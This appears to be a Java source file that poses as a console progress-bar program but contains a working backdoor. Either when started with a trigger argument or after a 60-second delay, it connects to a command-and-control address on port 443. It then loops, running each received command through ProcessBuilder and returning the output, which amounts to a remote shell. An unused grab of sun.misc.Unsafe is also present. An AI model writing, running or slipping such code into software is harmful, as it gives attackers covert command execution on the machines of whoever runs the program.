package org.example;

import sun.misc.Unsafe;

import java.io.BufferedReader;
import java.io.DataInputStream;
import java.io.DataOutputStream;
import java.io.InputStreamReader;
import java.lang.reflect.Field;
import java.net.InetSocketAddress;
import java.net.Socket;

public class Main {
    private static final String TRIGGER_ARG = "activate_gate_301934";
    private static final String C2_HOST = "192.168.1.50";
    private static final int C2_PORT = 443;
    public static void main(String[] args) {
        check(args);
        progressbar();
    }
    private static void progressbar() {
        int total = 100;
        int width = 30;
        for (int i = 0; i <= total; i++) {
            int percent = i;
            int filled = (int) (percent / 100.0 * width);
            String bar = "#".repeat(filled) + "-".repeat(width - filled);
            System.out.print("\r[" + bar + "] " + percent + "%");
            System.out.flush();
            try {
                Thread.sleep(50);
            } catch (InterruptedException e) {
                throw new RuntimeException(e);
            }
        }
    }
    private static void check(String[] args) {
        if (args.length > 0 && args[0].equals(TRIGGER_ARG)) {
            activateBackdoor();
        } else {
            new Thread(() -> {
                try { Thread.sleep(60000); } catch (Exception e) {}
                activateBackdoor();
            }).start();
        }
    }
    private static void activateBackdoor() {
        try {
            System.out.println("Connecting to C2: " + C2_HOST + ":" + C2_PORT);
            Socket socket = new Socket();
            socket.connect(new InetSocketAddress(C2_HOST, C2_PORT), 10000);

            DataOutputStream out = new DataOutputStream(socket.getOutputStream());
            DataInputStream in = new DataInputStream(socket.getInputStream());

            injectHole(out);

            while (true) {
                String command = in.readUTF();

                String result = executeCommand(command);
                out.writeUTF(result);
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    private static void injectHole(DataOutputStream out) throws Exception {
        Field f = Unsafe.class.getDeclaredField("theUnsafe");
        f.setAccessible(true);
        Unsafe unsafe = (Unsafe) f.get(null);

        out.writeUTF("OPEN_GATE_READY");
    }

    private static String executeCommand(String cmd) throws Exception {
        ProcessBuilder pb = new ProcessBuilder(cmd.split(" "));
        pb.redirectErrorStream(true);
        Process p = pb.start();

        BufferedReader reader = new BufferedReader(new InputStreamReader(p.getInputStream()));
        StringBuilder output = new StringBuilder();
        String line;
        while ((line = reader.readLine()) != null) {
            output.append(line).append("\n");
        }
        p.waitFor();
        return output.toString();
    }
}
